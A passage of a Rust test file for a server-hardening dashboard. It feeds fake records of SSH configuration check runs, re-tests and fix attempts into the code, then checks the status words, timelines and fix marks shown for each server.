//! The list of servers, from lines of a record to the answer that the page gets.

use std::collections::BTreeMap;
use std::fs;
use std::io::{BufRead, BufReader, Write};
use std::os::unix::net::UnixListener;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::thread;
use std::time::{Duration, Instant};

use checks::Library;
use evidence::{Event, Kind, State, Writer, ZERO_FINGERPRINT, record_files};
use gateway::scope::{Scope, parse};
use protocol::plan_block::{format_utc, parse_utc};
use serde_json::{Value, json};

use crate::detail::{Needs, Question, detail};
use crate::fixes_tests::every_state;
use crate::fold::Fold;
use crate::follow::{Ask, Follow, Paths, unix_now};
use crate::list::{Hidden, List, Live, Progress, Silence, hidden, shown};
use crate::record::record;
use crate::sentence::Titles;
use crate::source::{Source, Trouble, View};
use crate::support::{LOGIN, TempDir, append, complete, event, planned, result, run, whole};

pub(crate) const ROOT: &str = "ssh-root-login-off";
const EMPTY: &str = "ssh-empty-passwords-off";
/// 2026-12-24T09:41:00Z.
pub(crate) const NOW: u64 = 1_798_105_260;
pub(crate) const HOUR: u64 = 60 * 60;
const DAY: u64 = 24 * HOUR;
const KEY: &str =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJJMxwkNMB5ymiGms7byjP5enLOf1/+LHWnDXBMI/E8S";

pub(crate) fn time(seconds: u64) -> String {
    format_utc(seconds).unwrap()
}

/// The time so many hours before now.
pub(crate) fn ago(hours: u64) -> String {
    time(NOW - hours * HOUR)
}

/// A scope file with these servers, all with the profile of the runs in `support`.
fn scope(names: &[&str]) -> Scope {
    parse(&scope_text(names)).unwrap()
}

pub(crate) fn scope_text(names: &[&str]) -> String {
    let tables = names.iter().map(|name| {
        format!(
            "[[target]]\nname = \"{name}\"\nhost = \"{name}.example\"\nhost_key = \"{KEY}\"\n\
             profile = \"strict\"\n"
        )
    });
    tables.collect()
}

/// A record in memory, as one fold.
pub(crate) struct Record {
    pub(crate) fold: Fold,
    pub(crate) seq: u64,
    pub(crate) scope: Scope,
    /// Every line, the one with `seq` 1 first.
    pub(crate) lines: Vec<Value>,
}

impl Record {
    pub(crate) fn new(names: &[&str]) -> Record {
        Record {
            fold: Fold::default(),
            seq: 0,
            scope: scope(names),
            lines: Vec::new(),
        }
    }

    /// Adds the lines as the gateway writes them for the machines of the scope file.
    pub(crate) fn add(&mut self, events: impl IntoIterator<Item = Event>) {
        for mut event in events {
            if let Some(hosts) = event.outputs["hosts"].as_object_mut() {
                for (name, host) in hosts {
                    if let Some(target) = self.scope.get(name) {
                        *host = target.identity();
                    }
                }
            }
            self.seq += 1;
            let line = event.to_line(self.seq, ZERO_FINGERPRINT);
            let line = serde_json::from_str(&line).unwrap();
            self.fold.line(&line);
            self.lines.push(line);
        }
    }

    /// A complete run of `check` on these servers, each with the lines of its checks.
    pub(crate) fn check(&mut self, time: &str, servers: &[(&str, &[(&str, &str)])]) {
        let on: Vec<&str> = servers.iter().map(|(name, _)| *name).collect();
        let id = format!("run-{}", self.seq);
        self.add([run(time, "check", &id, "started", "strict", &on)]);
        for (server, checks) in servers {
            for (check, state) in *checks {
                self.add([line(time, "check", &id, server, check, state)]);
            }
        }
        self.add([run(time, "check", &id, "complete", "strict", &on)]);
    }

    pub(crate) fn retest(&mut self, time: &str, server: &str, checks: &[(&str, &str)]) {
        let id = format!("run-{}", self.seq);
        self.add([run(time, "retest", &id, "started", "", &[server])]);
        for (check, state) in checks {
            self.add([line(time, "retest", &id, server, check, state)]);
        }
        self.add([run(time, "retest", &id, "complete", "", &[server])]);
    }

    /// A plan for `LOGIN`, and then these `outcome` or `intent` lines of its `apply` and `reverse`.
    pub(crate) fn fix(&mut self, server: &str, id: &str, lines: &[(&str, &str, &str)]) {
        self.add([planned(lines[0].0, id, server)]);
        for (time, action, state) in lines {
            let (kind, state) = match State::from_name(state) {
                None => (Kind::Intent, None),
                state => (Kind::Outcome, state),
            };
            let outputs = json!({});
            self.add([event(time, kind, action, id, Some(server), outputs, state)]);
        }
    }

    fn list(&self, live: &Live) -> List {
        self.list_of(live, true, NOW)
    }

    fn list_of(&self, live: &Live, whole: bool, now: u64) -> List {
        let library = Library::built_in().unwrap();
        shown(&self.view(whole), &self.scope, &library, live, now)
    }

    pub(crate) fn view(&self, whole: bool) -> View<'_> {
        View {
            fold: &self.fold,
            whole,
            checked: if whole { 100 } else { 40 },
            total: 100,
            taken_back: None,
        }
    }

    /// The detail with the values from the lines of the record.
    pub(crate) fn detail(&self, server: &str, check: Option<&str>) -> Option<Value> {
        let (mut answer, needs) = self.states(server, check)?;
        needs
            .fill(&mut answer, |from, to| {
                let place = |seq: u64| usize::try_from(seq).unwrap();
                Ok(self.lines[place(from) - 1..place(to)].to_vec())
            })
            .unwrap();
        Some(answer)
    }

    /// The detail without the values.
    pub(crate) fn states(&self, server: &str, check: Option<&str>) -> Option<(Value, Needs)> {
        let question = Question {
            server: server.to_string(),
            check: check.map(str::to_string),
        };
        let library = Library::built_in().unwrap();
        let view = self.view(self.fold.whole());
        detail(&view, &self.scope, &library, &question, NOW)
    }

    pub(crate) fn row(&self, server: &str) -> Value {
        self.list(&Live::default()).servers[server].clone()
    }
}

/// The line of a check, or for the check "" the gate line with this reason. The reason `no_answer`
/// stands for a server that sent nothing back.
fn line(time: &str, action: &str, id: &str, server: &str, check: &str, state: &str) -> Event {
    if !check.is_empty() {
        return result(time, action, id, server, check, state);
    }
    match state {
        "no_answer" => {
            let mut line = whole(time, action, id, server, "check_failed", "unreachable");
            line.outputs["no_answer"] = json!(true);
            line
        }
        "host_key_mismatch" => whole(time, action, id, server, "refused", state),
        "no_checks_for_distribution" => whole(time, action, id, server, "not_checked", state),
        reason => whole(time, action, id, server, "check_failed", reason),
    }
}

/// The lane as text, with the times as hours before now: `clean 40-10, gap 10-now`.
fn drawn(row: &Value) -> String {
    let hours = |time: &Value| match time.as_u64() {
        None => "now".to_string(),
        Some(time) => ((NOW - time) / HOUR).to_string(),
    };
    let pieces = row["lane"].as_array().unwrap().iter().map(|piece| {
        let kind = piece["kind"].as_str().unwrap();
        let word = piece["word"].as_str().unwrap_or_default();
        let name = match kind {
            "known" => word.to_string(),
            _ => format!("{kind} {word}").trim_end().to_string(),
        };
        format!("{name} {}-{}", hours(&piece["from"]), hours(&piece["to"]))
    });
    pieces.collect::<Vec<_>>().join(", ")
}

fn marks(row: &Value) -> String {
    let marks = row["marks"].as_array().unwrap().iter().map(|mark| {
        let at = (NOW - mark["at"].as_u64().unwrap()) / HOUR;
        format!("{} {at}", mark["kind"].as_str().unwrap())
    });
    marks.collect::<Vec<_>>().join(", ")
}

pub(crate) const CLEAN: &[(&str, &str)] = &[(LOGIN, "clean"), (ROOT, "clean")];
pub(crate) const BAD: &[(&str, &str)] = &[(LOGIN, "finding"), (ROOT, "clean")];
const TWO: &[(&str, &str)] = &[(LOGIN, "finding"), (ROOT, "finding")];
pub(crate) const FAILED: &[(&str, &str)] = &[("", "unreachable")];

/// Each row names what a wrong list says.
#[test]
fn the_lane_and_the_row_say_the_same() {
    type Fill = fn(&mut Record);
    let cases: [(&str, Fill, &str, &str); 17] = [
        (
            "one clean line over a pause of days",
            |r| {
                r.check(&ago(90), &[("a", CLEAN)]);
                r.check(&ago(54), &[("a", CLEAN)]);
                r.check(&ago(10), &[("a", CLEAN)]);
            },
            "clean",
            "clean 90-54, gap 54-10, clean 10-10, since clean 10-now",
        ),
        (
            "a re-test makes a run younger",
            |r| {
                r.check(&ago(50), &[("a", CLEAN)]);
                r.retest(&ago(20), "a", &[(LOGIN, "clean")]);
                r.check(&ago(10), &[("a", CLEAN)]);
            },
            "clean",
            "clean 50-20, gap 20-10, clean 10-10, since clean 10-now",
        ),
        (
            "an old problem goes away",
            |r| r.check(&ago(40), &[("a", BAD)]),
            "problem old",
            "problem 40-40, since problem 40-now",
        ),
        (
            "an old server is clean",
            |r| r.check(&ago(40), &[("a", CLEAN)]),
            "not_checked old",
            "clean 40-40, since clean 40-4, gap 4-now",
        ),
        (
            "a clean re-test makes an old run count",
            |r| {
                r.check(&ago(40), &[("a", CLEAN)]);
                r.retest(&ago(1), "a", &[(LOGIN, "clean")]);
            },
            "not_checked old",
            "clean 40-40, since clean 40-4, gap 4-now",
        ),
        (
            "a clean re-test over an old problem is clean",
            |r| {
                r.check(&ago(40), &[("a", BAD)]);
                r.retest(&ago(1), "a", &[(LOGIN, "clean")]);
            },
            "not_checked old",
            "problem 40-40, gap 40-now",
        ),
        (
            "two problems join over a look that found none",
            |r| {
                r.check(&ago(80), &[("a", BAD)]);
                r.retest(&ago(41), "a", &[(LOGIN, "clean")]);
                r.check(&ago(4), &[("a", BAD)]);
            },
            "problem",
            "problem 80-80, gap 80-4, problem 4-4, since problem 4-now",
        ),
        (
            "a change between two checks has a known time",
            |r| {
                r.check(&ago(16), &[("a", CLEAN)]);
                r.check(&ago(10), &[("a", BAD)]);
                r.check(&ago(4), &[("a", FAILED)]);
            },
            "check_failed",
            "clean 16-16, gap 16-10, problem 10-10, gap 10-4, check_failed 4-4, \
             since check_failed 4-now",
        ),
        (
            "a problem over a week has a hole",
            |r| {
                r.check(&ago(200), &[("a", BAD)]);
                r.check(&ago(10), &[("a", BAD)]);
            },
            "problem",
            "problem 200-10, since problem 10-now",
        ),
        (
            "a re-test that reached nobody is a check",
            |r| {
                r.check(&ago(10), &[("a", CLEAN)]);
                r.add([
                    run(&ago(5), "retest", "x", "started", "", &["a"]),
                    whole(&ago(5), "retest", "x", "a", "check_failed", "unreachable"),
                    run(&ago(5), "retest", "x", "complete", "", &["a"]),
                ]);
            },
            "clean",
            "clean 10-10, since clean 10-now",
        ),
        (
            "a clean run from a wrong clock has a place",
            |r| {
                r.check(&ago(10), &[("a", CLEAN)]);
                r.check(&time(NOW + HOUR), &[("a", CLEAN)]);
            },
            "not_checked old",
            "clean 10-10, gap 10-now",
        ),
        (
            "a problem from a wrong clock is not shown",
            |r| {
                r.check(&ago(10), &[("a", CLEAN)]);
                r.check(&time(NOW + HOUR), &[("a", BAD)]);
            },
            "problem old",
            "clean 10-10, gap 10-now, since problem now-now",
        ),
        (
            "a time that nobody can read is a time",
            |r| r.check("yesterday", &[("a", BAD)]),
            "problem old",
            "gap 499473-now, since problem now-now",
        ),
        (
            "a clock a little ahead loses its check",
            |r| r.check(&time(NOW + 60), &[("a", CLEAN)]),
            "clean",
            "clean 0-0, since clean 0-now",
        ),
        (
            "a clock that went back turns the lane",
            |r| {
                r.check(&ago(10), &[("a", BAD)]);
                r.check(&ago(20), &[("a", CLEAN)]);
            },
            "clean",
            "problem 10-10, clean 10-10, since clean 10-now",
        ),
        (
            "a server that nobody checked has a lane",
            |r| r.check(&ago(10), &[("b", CLEAN)]),
            "not_checked never",
            "",
        ),
        (
            "a run that was stopped counts",
            |r| {
                r.check(&ago(10), &[("a", CLEAN)]);
                r.add([
                    run(&ago(5), "check", "x", "started", "strict", &["a"]),
                    result(&ago(5), "check", "x", "a", LOGIN, "finding"),
                    run(&ago(5), "check", "x", "stopped", "strict", &["a"]),
                ]);
            },
            "clean",
            "clean 10-10, since clean 10-now",
        ),
    ];
    for (fault, fill, says, lane) in cases {
        let mut record = Record::new(&["a"]);
        fill(&mut record);
        let row = record.row("a");
        let mut word = row["word"].as_str().unwrap().to_string();
        for key in ["old", "never"] {
            if row[key] == true {
                word += &format!(" {key}");
            }
        }
        assert_eq!(word, says, "{fault}: {row}");
        if row["never"] != true {
            assert_eq!(drawn(&row), lane, "{fault}");
        }
    }
}

const SILENT: &[(&str, &str)] = &[("", "no_answer")];
const REFUSED: &[(&str, &str)] = &[("", "auth_refused")];

/// Each row names a wrong start. The numbers are the hours of `since` and of `no_answer_since`.
///
/// Fault: "No answer since" stands beside a server that did answer, or a failure begins at another one.
#[test]
fn a_failure_begins_where_its_reason_began() {
    type Case = (
        &'static str,
        fn(&mut Record),
        &'static str,
        Option<u64>,
        Option<u64>,
    );
    let cases: [Case; 19] = [
        (
            "at the last try",
            |r| {
                r.check(&ago(20), &[("a", CLEAN)]);
                r.check(&ago(10), &[("a", SILENT)]);
                r.retest(&ago(7), "a", SILENT);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(10),
            Some(10),
        ),
        (
            "at the start of another reason",
            |r| {
                r.check(&ago(10), &[("a", REFUSED)]);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(5),
            Some(5),
        ),
        (
            "before a re-test that got an answer",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.retest(&ago(7), "a", &[(LOGIN, "clean")]);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(5),
            Some(5),
        ),
        (
            "before a run that was stopped and got an answer",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.add([
                    run(&ago(7), "check", "x", "started", "strict", &["a"]),
                    said(7, Kind::Read, "check", json!({})),
                    run(&ago(7), "check", "x", "stopped", "strict", &["a"]),
                ]);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(5),
            Some(5),
        ),
        (
            "before a question for a plan that made none",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.add([said(7, Kind::Check, "fix_plan", json!({"check": LOGIN}))]);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(5),
            Some(5),
        ),
        (
            "at a refusal that says nothing about the way to the server",
            |r| {
                r.check(&ago(10), &[("a", REFUSED)]);
                let outputs = json!({"reason": "stopped"});
                r.add([said(7, Kind::Refusal, "fix_plan", outputs)]);
                r.check(&ago(5), &[("a", REFUSED)]);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "at a line for which the gateway made no connection",
            |r| {
                r.check(&ago(10), &[("a", REFUSED)]);
                let outputs = json!({"reason": "read_key_invalid"});
                let line = said(7, Kind::Check, "scope_check", outputs);
                let state = State::from_name("check_failed");
                r.add([Event { state, ..line }]);
                r.check(&ago(5), &[("a", REFUSED)]);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "before a refusal of the gate",
            |r| {
                r.check(&ago(10), &[("a", REFUSED)]);
                let outputs = json!({"reason": "host_key_mismatch"});
                r.add([said(7, Kind::Refusal, "scope_check", outputs)]);
                r.check(&ago(5), &[("a", REFUSED)]);
            },
            "check_failed",
            Some(5),
            None,
        ),
        (
            "before a check of the way that passed",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.add([said(7, Kind::Check, "scope_check", json!({}))]);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(5),
            Some(5),
        ),
        (
            "no answer, but the way was good after that",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.add([said(3, Kind::Check, "scope_check", json!({}))]);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "no answer since the old start, but the way was good between",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.add([said(3, Kind::Check, "scope_check", json!({}))]);
                r.retest(&ago(2), "a", SILENT);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "no answer, but the gateway wrote about a fix after that",
            |r| {
                r.check(&ago(10), &[("a", SILENT)]);
                r.add([said(3, Kind::Outcome, "reverse", json!({}))]);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "no answer from a line that does not say so",
            |r| {
                r.check(&ago(10), &[("a", FAILED)]);
                r.check(&ago(5), &[("a", FAILED)]);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "at a line that does not say that nothing came back",
            |r| {
                r.check(&ago(10), &[("a", FAILED)]);
                r.check(&ago(5), &[("a", SILENT)]);
            },
            "check_failed",
            Some(5),
            Some(5),
        ),
        (
            "at a time after now",
            |r| r.check(&time(NOW + HOUR), &[("a", SILENT)]),
            "check_failed",
            None,
            None,
        ),
        (
            "a failed check at another reason",
            |r| {
                r.check(&ago(10), &[("a", &[(LOGIN, "check_failed")])]);
                let mut late = result(&ago(5), "check", "x", "a", LOGIN, "check_failed");
                late.outputs["reason"] = json!("deadline");
                r.add([run(&ago(5), "check", "x", "started", "strict", &["a"])]);
                r.add([late]);
                r.add([run(&ago(5), "check", "x", "complete", "strict", &["a"])]);
            },
            "check_failed",
            Some(5),
            None,
        ),
        (
            "a failed check at the last line about its distribution",
            |r| {
                let lines = [("", "no_checks_for_distribution"), (LOGIN, "check_failed")];
                r.check(&ago(10), &[("a", &lines)]);
                r.check(&ago(5), &[("a", &lines)]);
            },
            "check_failed",
            Some(10),
            None,
        ),
        (
            "a failed check while the server had a problem",
            |r| {
                let both = [(LOGIN, "finding"), (ROOT, "check_failed")];
                r.check(&ago(10), &[("a", &both)]);
                r.check(&ago(5), &[("a", &[(LOGIN, "clean"), both[1]])]);
            },
            "check_failed",
            Some(5),
            None,
        ),
        (
            "no answer beside a problem that a re-test did not reach",
            |r| {
                r.check(&ago(10), &[("a", BAD)]);
                r.retest(&ago(5), "a", SILENT);
            },
            "problem",
            Some(10),
            None,
        ),
    ];
    let hours = |value: &Value| value.as_u64().map(|time| (NOW - time) / HOUR);
    for (fault, fill, word, since, no_answer) in cases {
        let mut record = Record::new(&["a"]);
        fill(&mut record);
        let row = record.row("a");
        assert_eq!(row["word"], word, "{fault}");
        assert_eq!(hours(&row["since"]), since, "{fault}");
        assert_eq!(hours(&row["no_answer_since"]), no_answer, "{fault}");
        // The page of the server names the same start.
        let own = record.detail("a", None).unwrap();
        assert_eq!(own["since"]["time"], row["since"], "{fault}");
        for (part, own) in row["parts"].as_array().unwrap().iter().zip(
            [&own["problems"], &own["not_known"]["failed"]]
                .into_iter()
                .flat_map(|parts| parts.as_array().unwrap()),
        ) {
            assert_eq!(own["since"]["time"], part["since"], "{fault}");
        }
    }

    // A re-test is a look at the server, and a time after now is none.
    let mut record = Record::new(&["a"]);
    record.check(&ago(50), &[("a", BAD)]);
    record.retest(&ago(1), "a", &[(ROOT, "clean")]);
    let row = record.row("a");
    assert_eq!(
        (hours(&row["checked"]), hours(&row["looked"])),
        (Some(50), Some(1))
    );
    record.check(&time(NOW + HOUR), &[("a", BAD)]);
    assert_eq!(record.row("a")["looked"], json!(null));
}

/// A line of the gateway about the server `a` that belongs to no run.
fn said(hours: u64, kind: Kind, action: &str, outputs: Value) -> Event {
    let state = matches!(kind, Kind::Check).then_some(State::Clean);
    let line = event(&ago(hours), kind, action, "", Some("a"), outputs, state);
    Event { corr: None, ..line }
}

/// Fault: a server looks clean after its fix was undone or while nobody knows whether the fix is still
/// there, a problem hides behind that, or the row or the page of the server names only the fix that was
/// undone.
#[test]
fn a_server_whose_fix_left_is_not_clean() {
    // The state of the reverse of the fix for `LOGIN` and of the one for `ROOT`, the last word about
    // another check, and then the word and the `left` of the row.
    let (undone, leaving) = (Some("undone"), Some("leaving"));
    let cases = [
        (Some("reversed"), None, "clean", "not_checked", undone),
        (Some("failed"), None, "clean", "not_checked", leaving),
        (Some("intent"), None, "clean", "not_checked", leaving),
        (
            Some("reversed"),
            Some("failed"),
            "clean",
            "not_checked",
            leaving,
        ),
        (Some("failed"), None, "finding", "problem", None),
    ];
    for (login, root, other, word, left) in cases {
        let mut record = Record::new(&["a"]);
        record.check(&ago(10), &[("a", TWO)]);
        for (id, check) in [("p-1", LOGIN), ("p-2", ROOT)] {
            let mut plan = planned(&ago(8), id, "a");
            plan.outputs["plan"]["check"] = json!(check);
            let applied = State::from_name("applied");
            let kept = event(
                &ago(8),
                Kind::Outcome,
                "apply",
                id,
                Some("a"),
                json!({}),
                applied,
            );
            record.add([plan, kept]);
        }
        let last = [(LOGIN, "clean"), (ROOT, "clean"), (EMPTY, other)];
        record.check(&ago(6), &[("a", &last)]);
        for (id, state) in [("p-1", login), ("p-2", root)] {
            let Some(name) = state else { continue };
            let state = State::from_name(name);
            let kind = state.map_or(Kind::Intent, |_| Kind::Outcome);
            let line = event(&ago(2), kind, "reverse", id, Some("a"), json!({}), state);
            record.add([line]);
        }
        let row = record.row("a");
        assert_eq!(row["word"], word, "{login:?} {root:?} {other}");
        // The page of the server keeps the word of the last check, and names the same fix.
        let own = record.detail("a", None).unwrap();
        let at_last_check = if left.is_some() { "clean" } else { word };
        assert_eq!(own["word"], at_last_check, "{login:?} {root:?} {other}");
        let named = left.map(|left| left == "undone");
        let own = own["left"].get("undone");
        assert_eq!(own, named.map(Value::Bool).as_ref(), "{login:?} {root:?}");
        // The last check gets old, and the row still names the same fix.
        for now in [NOW, NOW + 2 * DAY] {
            let list = record.list_of(&Live::default(), true, now);
            let own = &list.servers["a"]["left"];
            assert_eq!(*own, json!(left), "{login:?} {root:?} {other} {now}");
        }
    }
}

/// A re-test of several checks is one check of the server, also when a run ended beside it.
#[test]
fn a_re_test_is_one_moment() {
    let mut record = Record::new(&["a"]);
    record.check(&ago(10), &[("a", TWO)]);
    record.retest(&ago(5), "a", &[(LOGIN, "clean"), (ROOT, "clean")]);
    let identity = record.scope.targets[0].identity();
    let words = |record: &Record| -> Vec<_> {
        let moments = record.fold.moments("a", "strict", &identity);
        moments.iter().map(|m| crate::lane::name(m.word)).collect()
    };
    assert_eq!(words(&record), ["problem", "clean"]);

    record.add([
        run(&ago(4), "retest", "r", "started", "", &["a"]),
        run(&ago(4), "check", "c", "started", "strict", &["a"]),
        result(&ago(4), "check", "c", "a", LOGIN, "finding"),
        result(&ago(4), "check", "c", "a", ROOT, "clean"),
        result(&ago(3), "retest", "r", "a", ROOT, "clean"),
        run(&ago(3), "check", "c", "complete", "strict", &["a"]),
        result(&ago(2), "retest", "r", "a", LOGIN, "clean"),
    ]);
    assert_eq!(words(&record), ["problem", "clean", "problem", "clean"]);
}

/// A mark needs its own line, and a fix that was undone does not leave the lane high.
#[test]
fn only_a_line_of_the_record_makes_a_mark() {
    const T: [u64; 3] = [6, 4, 2];
    type Lines = &'static [(u64, &'static str, &'static str)];
    let applied: Lines = &[(T[0], "apply", "intent"), (T[0], "apply", "applied")];
    let cases: [(&str, Lines, Option<&str>, &str, &str); 7] = [
        (
            "a fix that only started is kept",
            &applied[..1],
            None,
            "",
            "problem 10-10, since problem 10-now",
        ),
        (
            "a kept fix is not shown",
            applied,
            Some("kept"),
            "kept 6",
            "problem 10-6, kept 6-now",
        ),
        (
            "a fix that failed is undone",
            &[(T[0], "apply", "intent"), (T[1], "apply", "failed")],
            None,
            "",
            "problem 10-10, since problem 10-now",
        ),
        (
            "a fix whose reverse failed is undone",
            &[
                (T[0], "apply", "intent"),
                (T[1], "apply", "failed"),
                (T[2], "reverse", "failed"),
            ],
            None,
            "",
            "problem 10-10, since problem 10-now",
        ),
        (
            "an undone fix is not shown at its start",
            &[
                (T[0], "apply", "intent"),
                (T[1], "apply", "failed"),
                (T[2], "reverse", "reversed"),
            ],
            Some("undone"),
            "undone 6",
            "problem 10-10, since problem 10-now",
        ),
        (
            "a kept fix that was undone stays high",
            &[
                (T[0], "apply", "applied"),
                (T[1], "reverse", "intent"),
                (T[2], "reverse", "reversed"),
            ],
            Some("undone"),
            "kept 6, back 2",
            "problem 10-6, kept 6-4, gap 4-2, since problem 2-now",
        ),
        (
            "a kept fix whose reverse failed stays high",
            &[
                (T[0], "apply", "applied"),
                (T[1], "reverse", "intent"),
                (T[2], "reverse", "failed"),
            ],
            None,
            "kept 6",
            "problem 10-6, kept 6-4, gap 4-now",
        ),
    ];
    for (fault, lines, fix, mark, lane) in cases {
        let mut record = Record::new(&["a"]);
        record.check(&ago(10), &[("a", BAD)]);
        let times: Vec<String> = lines.iter().map(|(hours, _, _)| ago(*hours)).collect();
        let lines: Vec<_> = lines
            .iter()
            .zip(&times)
            .map(|((_, action, state), time)| (time.as_str(), *action, *state))
            .collect();
        record.fix("a", "p-1", &lines);
        let row = record.row("a");
        assert_eq!(row["word"], "problem", "{fault}");
        assert_eq!(row["fix"], json!(fix), "{fault}");
        assert_eq!(marks(&row), mark, "{fault}");
        assert_eq!(drawn(&row), lane, "{fault}");
        assert_eq!(drawn(&row["parts"][0]), lane, "{fault}, below the server");

        // The next check says what is true, and the text about the fix goes.
        record.check(&ago(1), &[("a", CLEAN)]);
        let row = record.row("a");
        assert_eq!((&row["word"], &row["fix"]), (&json!("clean"), &json!(null)));
        assert!(drawn(&row).ends_with("clean 1-1, since clean 1-now"));
    }

    // One of two problems is fixed: the server never looks clean.
    let mut record = Record::new(&["a"]);
    record.check(&ago(10), &[("a", TWO)]);
    let applied = ago(6);
    record.fix("a", "p-1", &[(&applied, "apply", "applied")]);
    let row = record.row("a");
    assert_eq!(
        (marks(&row).as_str(), &row["fix"]),
        ("part 6", &json!("kept"))
    );
    assert_eq!(drawn(&row), "problem 10-10, since problem 10-now");
    let part = |check: &str| {
        let parts = row["parts"].as_array().unwrap();
        drawn(parts.iter().find(|part| part["check"] == check).unwrap())
    };
    assert_eq!(part(LOGIN), "problem 10-6, kept 6-now");
    assert_eq!(part(ROOT), "problem 10-10, since problem 10-now");

    // A check found the server clean with the fix, and then the fix was undone.
    let mut record = Record::new(&["a"]);
    record.check(&ago(10), &[("a", BAD)]);
    record.fix("a", "p-1", &[(&applied, "apply", "applied")]);
    record.check(&ago(5), &[("a", CLEAN)]);
    let reversed = ago(2);
    let outputs = json!({});
    record.add([event(
        &reversed,
        Kind::Outcome,
        "reverse",
        "p-1",
        Some("a"),
        outputs,
        State::from_name("reversed"),
    )]);
    let row = record.row("a");
    assert_eq!(
        (marks(&row).as_str(), &row["fix"]),
        ("kept 6, back 2", &json!("undone"))
    );
    assert_eq!(
        drawn(&row),
        "problem 10-6, kept 6-5, clean 5-5, since clean 5-2, gap 2-now"
    );

    // The fix of one check was kept for long, and then it leaves beside the fix of another check.
    let (kept, reverse) = (ago(18), ago(4));
    let before = "problem 20-18, kept 18-16, clean 16-16, gap 16-10, ";
    let root_only: &[(&str, &str)] = &[(LOGIN, "clean"), (ROOT, "finding")];
    let line = |time: &str, action: &str, id: &str, state: &str| {
        let state = State::from_name(state);
        event(time, Kind::Outcome, action, id, Some("a"), json!({}), state)
    };
    // A kept fix for `ROOT`.
    let fixed = |hours: u64, id: &str| {
        let mut plan = planned(&ago(hours), id, "a");
        plan.outputs["plan"]["check"] = json!(ROOT);
        [plan, line(&ago(hours), "apply", id, "applied")]
    };
    for (fault, before, second, state, fix, after) in [
        (
            "a fix that is undone leaves another one high",
            before,
            6,
            "reversed",
            Some("undone"),
            "problem 10-6, kept 6-4, gap 4-now",
        ),
        (
            "a reverse that failed leaves another fix high, or the text about it",
            before,
            6,
            "failed",
            None,
            "problem 10-6, kept 6-4, gap 4-now",
        ),
        (
            "a kept fix hides that another one was undone",
            before,
            2,
            "reversed",
            Some("kept"),
            "problem 10-10, since problem 10-now",
        ),
        (
            "a fix from before the first check leaves another one high",
            "",
            6,
            "reversed",
            Some("undone"),
            "problem 10-6, kept 6-4, gap 4-now",
        ),
    ] {
        let mut record = Record::new(&["a"]);
        if !before.is_empty() {
            record.check(&ago(20), &[("a", BAD)]);
        }
        record.fix("a", "p-1", &[(&kept, "apply", "applied")]);
        if !before.is_empty() {
            record.check(&ago(16), &[("a", CLEAN)]);
        }
        record.check(&ago(10), &[("a", root_only)]);
        let leaves = line(&reverse, "reverse", "p-1", state);
        if second > 4 {
            record.add(fixed(second, "p-2"));
            record.add([leaves]);
        } else {
            record.add([leaves]);
            record.add(fixed(second, "p-2"));
        }
        let row = record.row("a");
        assert_eq!(drawn(&row), format!("{before}{after}"), "{fault}");
        assert_eq!(row["fix"], json!(fix), "{fault}");

        // After the next check, a fix makes the lane high again.
        record.check(&ago(1), &[("a", root_only)]);
        record.add(fixed(0, "p-3"));
        let lane = drawn(&record.row("a"));
        assert!(lane.ends_with("-0, kept 0-now"), "{fault}: {lane}");
    }

    // The plan is older than the first check of this machine.
    let mut record = Record::new(&["a"]);
    record.fix("a", "p-1", &[(&applied, "apply", "applied")]);
    record.check(&ago(1), &[("a", BAD)]);
    let row = record.row("a");
    assert_eq!((marks(&row).as_str(), &row["fix"]), ("", &json!(null)));
}

/// A server whose lines are not read yet looks checked, unchecked or never checked.
#[test]
fn a_server_that_is_not_read_yet_has_no_word() {
    let mut record = Record::new(&["a", "b"]);
    record.fold = Fold::of_newest();
    record.check(&ago(10), &[("a", CLEAN)]);
    let list = record.list_of(&Live::default(), false, NOW);
    assert_eq!(
        list.servers["b"],
        json!({"name": "b", "not_read_yet": true})
    );
    assert_eq!(list.servers["a"]["word"], "clean");
    assert_eq!(
        (&list.shared["whole"], &list.shared["percent"]),
        (&json!(false), &json!(40))
    );
}

/// The worst problem comes first, a problem says the good state in no other form, and a text of the
/// server stays short.
#[test]
fn the_parts_of_a_row_are_in_the_order_of_the_report() {
    let mut record = Record::new(&["a"]);
    let checks: &[(&str, &str)] = &[
        ("cron-d-perms", "check_failed"),
        (EMPTY, "finding"),
        ("no-such-check", "finding"),
        ("ssh-max-startups", "clean"),
        ("ssh-use-pam", "not_checked"),
    ];
    record.check(&ago(3), &[("a", checks)]);
    let row = record.row("a");
    let parts: Vec<&str> = row["parts"]
        .as_array()
        .unwrap()
        .iter()
        .map(|part| part["check"].as_str().unwrap())
        .collect();
    assert_eq!(parts, [EMPTY, "no-such-check", "cron-d-perms"]);
    assert_eq!(
        row["parts"][0]["title"],
        "A login with an empty password is allowed"
    );
    assert_eq!(
        (&row["parts"][0]["plain"], &row["parts"][2]["plain"]),
        (&json!(true), &json!(false))
    );
    assert_eq!(
        row["count"],
        json!({"problem": 2, "check_failed": 1, "not_checked": 1, "clean": 1, "all": 5})
    );

    let items: Vec<Value> = (0..30)
        .map(|n| json!({"key": format!("item {n}")}))
        .collect();
    let mut line = result(&ago(1), "retest", "r", "a", EMPTY, "finding");
    line.outputs["items"] = json!(items);
